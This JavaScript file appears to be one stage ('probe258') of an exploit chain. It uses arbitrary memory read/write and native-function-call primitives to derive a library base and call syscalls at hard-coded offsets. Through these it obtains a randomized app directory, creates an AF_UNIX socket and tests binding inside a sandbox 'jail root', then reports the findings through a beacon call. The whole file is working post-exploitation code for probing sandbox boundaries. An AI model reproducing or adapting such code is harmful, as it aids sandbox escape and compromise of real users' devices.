// probe258 — AF_UNIX bind gate on the randomized app dir.
// Round 0: randomized_path(602, 0, pbuf, lenp) -> app dir name (relative).
// Round 1: socket(AF_UNIX, SOCK_STREAM) -> fd.
// Round 2: bind(fd, "<name>/p258_<nonce>") + errno.
// cwd is "/" (probe171), so the relative path resolves under the jail root.
const P258_SYS_RANDPATH = 602;

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let P258_pbuf = 0, P258_lenp = 0, P258_fd = -1, P258_bind = -2;

function P258_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function P258_sa(path) {
  const p = malloc(2 + path.length + 1);
  write8(p, 2 + path.length + 1);
  write8(p + 1, 1);
  for (let i = 0; i < path.length; i++) write8(p + 2 + i, path.charCodeAt(i) & 0xff);
  write8(p + 2 + path.length, 0);
  return { p, len: 2 + path.length + 1 };
}
function poc_prepare() {
  P258_pbuf = malloc(0x100);
  P258_lenp = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(P258_pbuf + i, 0);
  write64(P258_lenp, 0x100);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { address: S(0x1c200), args: [0, P258_pbuf, P258_lenp], tag: 'rpath' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 1) {
    return [
      { address: S(0x1bb10), args: [1, 1, 0], tag: 'srv' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fdN = P258_prev(1);
  P258_fd = fdN === null ? -1 : Number(fdN);
  const base = native_context.stage.backing;
  let name = '';
  for (let i = 0; i < 0x100; i++) {
    const c = stage_view.getUint8(P258_pbuf - base + i);
    if (c === 0) break;
    name += String.fromCharCode(c);
  }
  const nonce = ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);
  const path = name + '/p258_' + nonce;
  const sa = P258_sa(path);
  return [
    { address: S(0x1d210), args: [P258_fd, sa.p, sa.len], tag: 'bind' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 3; }
function poc_finish() {
  const base = native_context.stage.backing;
  let name = '';
  for (let i = 0; i < 0x100; i++) {
    const c = stage_view.getUint8(P258_pbuf - base + i);
    if (c === 0) break;
    name += String.fromCharCode(c);
  }
  const v = globalThis.POC_PREV;
  if (v && v[1] !== null && v[1] !== undefined) P258_bind = Number(BigInt.asIntN(64, v[1]));
  beacon('P258', `app=${name}|fd=${P258_fd}|bind=${P258_bind}`);
}
